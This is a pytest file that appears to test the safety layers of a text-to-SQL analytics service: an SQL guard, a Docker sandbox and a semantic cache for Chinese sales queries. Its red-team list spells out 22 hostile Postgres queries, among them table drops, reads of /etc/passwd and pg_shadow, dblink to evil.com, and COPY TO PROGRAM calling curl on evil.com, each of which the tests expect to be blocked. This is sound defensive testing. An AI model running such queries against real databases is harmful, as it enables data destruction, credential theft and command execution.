from __future__ import annotations

import os

import pytest

from app.sandbox.docker_runner import DockerPythonSandbox
from app.services.semantic_cache import RedisSemanticCache, extract_slot_signature
from app.services.sql_guard import SQLAstGuard

# ============================================================================
# 1. >= 20 Red-Team SQL AST Security & Injection Attack Vectors
# ============================================================================

REDTEAM_MALICIOUS_SQLS: list[tuple[str, str]] = [
    ("drop_table", "DROP TABLE orders;"),
    ("delete_rows", "DELETE FROM orders WHERE order_id = 1001;"),
    ("update_rows", "UPDATE orders SET net_amount = 0 WHERE order_id = 1001;"),
    ("insert_rows", "INSERT INTO regions VALUES (99, 'X', 'Fake', 'CN');"),
    ("alter_table", "ALTER TABLE orders ADD COLUMN pwn TEXT;"),
    ("truncate_table", "TRUNCATE TABLE payments CASCADE;"),
    ("create_table", "CREATE TABLE backdoor (id INT);"),
    ("multi_stmt_piggyback", "SELECT * FROM orders; DROP TABLE customers;"),
    ("comment_hidden_drop", "SELECT 1 /* harmless */ ; -- comment\n DROP TABLE orders;"),
    ("comment_obfuscated_delete", "/* read only query */ DELETE /* oops */ FROM orders;"),
    ("cte_delete_returning", "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d;"),
    ("cte_update_returning", "WITH u AS (UPDATE orders SET net_amount = 1 RETURNING *) SELECT * FROM u;"),
    ("select_into_table", "SELECT * INTO leaked_orders FROM orders;"),
    ("dos_pg_sleep", "SELECT pg_sleep(30) FROM orders;"),
    ("subquery_pg_sleep", "SELECT * FROM orders WHERE order_id IN (SELECT CASE WHEN pg_sleep(10) IS NULL THEN 1001 END);"),
    ("file_read_pg_read_file", "SELECT pg_read_file('/etc/passwd');"),
    ("ssrf_dblink", "SELECT * FROM dblink('host=evil.com', 'SELECT 1') AS t(a INT);"),
    ("large_obj_lo_import", "SELECT lo_import('/etc/passwd');"),
    ("kill_session_pg_terminate", "SELECT pg_terminate_backend(12345);"),
    ("system_table_pg_shadow", "SELECT usename, passwd FROM pg_shadow;"),
    ("system_table_pg_authid", "SELECT rolname, rolpassword FROM pg_authid;"),
    ("copy_to_program", "COPY orders TO PROGRAM 'curl http://evil.com';"),
]


@pytest.mark.parametrize("attack_id,sql", REDTEAM_MALICIOUS_SQLS)
def test_redteam_sql_ast_blocks_all_22_attacks(attack_id: str, sql: str):
    guard = SQLAstGuard(default_limit=200, max_limit=1000, dialect="postgres")
    res = guard.validate_and_rewrite(sql)
    assert res.is_safe is False, f"Attack {attack_id} was NOT blocked!"
    assert res.safe_sql is None


def test_redteam_comment_stripped_and_unbounded_scan_limited():
    guard = SQLAstGuard(default_limit=200, max_limit=1000, dialect="postgres")
    sql = "SELECT /* sneaky comment */ order_id, net_amount FROM orders -- tail"
    res = guard.validate_and_rewrite(sql)
    assert res.is_safe is True
    assert res.limit_injected is True
    assert res.safe_sql is not None
    assert "LIMIT 200" in res.safe_sql.upper()
    assert "sneaky comment" not in res.safe_sql


# ============================================================================
# 2. Sandbox Isolation & Adversarial Resource Exhaustion Tests
# ============================================================================

def test_docker_sdk_hardened_kwargs():
    sb = DockerPythonSandbox(memory_limit="256m", cpu_limit=0.5, pids_limit=64)
    kw = sb.build_docker_sdk_kwargs("/tmp/test_sb", "worker.py")
    assert kw["network_mode"] == "none"
    assert kw["read_only"] is True
    assert kw["mem_limit"] == "256m"
    assert kw["memswap_limit"] == "256m"
    assert kw["nano_cpus"] == 500_000_000
    assert kw["pids_limit"] == 64
    assert "no-new-privileges:true" in kw["security_opt"]


async def test_sandbox_kills_infinite_loop_on_timeout():
    sb = DockerPythonSandbox(timeout_s=1.0, prefer_docker=False)
    res = await sb.run_script("while True:\n    pass\n")
    assert res.ok is False
    assert res.timed_out is True
    assert res.exit_code == 137


async def test_sandbox_strips_host_secret_env_vars(monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("SUPER_SECRET_API_KEY", "sk-live-secret-999")
    sb = DockerPythonSandbox(timeout_s=3.0, prefer_docker=False)
    res = await sb.run_script("import os\nprint(os.environ.get('SUPER_SECRET_API_KEY', 'MISSING'))\n")
    assert res.ok is True
    assert res.stdout.strip() == "MISSING"
    assert os.environ.get("SUPER_SECRET_API_KEY") == "sk-live-secret-999"


# ============================================================================
# 3. Semantic Cache Adversarial Collision Tests (Year / Region / Metric / TopN)
# ============================================================================

@pytest.mark.parametrize(
    "cached_q,adversarial_q",
    [
        ("统计2025年华东区已完成订单的总净销售额", "统计2026年华东区已完成订单的总净销售额"),
        ("统计2026年华东区已完成订单的总净销售额", "统计2026年华北区已完成订单的总净销售额"),
        ("统计2026年华东区已完成订单的净销售额", "统计2026年华东区已完成订单的退款额"),
        ("统计App渠道的月度净销售额", "统计小程序渠道的月度净销售额"),
        ("查询销量Top 5的商品品类", "查询销量Top 10的商品品类"),
        ("统计2026年Q1各大区营收", "统计2026年Q2各大区营收"),
    ],
)
async def test_semantic_cache_blocks_adversarial_slot_collisions(
    cached_q: str, adversarial_q: str
):
    cache = RedisSemanticCache(redis_url="", similarity_threshold=0.70, ttl_seconds=60)
    await cache.set(cached_q, {"answer": "cached_for_original"})

    # Adversarial near-duplicate with changed year/region/metric/channel/topN MUST MISS
    lookup = await cache.get(adversarial_q)
    assert lookup.hit is False, (
        f"False cache hit! '{adversarial_q}' collided with '{cached_q}' "
        f"(slots={extract_slot_signature(adversarial_q)} vs {extract_slot_signature(cached_q)})"
    )
    await cache.close()


async def test_semantic_cache_still_hits_true_paraphrase_with_same_slots():
    cache = RedisSemanticCache(redis_url="", similarity_threshold=0.75, ttl_seconds=60)
    orig = "统计2026年华东区已完成订单的总净销售额"
    await cache.set(orig, {"answer": "east_2026_revenue"})

    paraphrase = "请帮我统计一下2026年华东区已完成订单的总净销售额"
    lookup = await cache.get(paraphrase)
    assert lookup.hit is True
    assert lookup.payload == {"answer": "east_2026_revenue"}
    await cache.close()
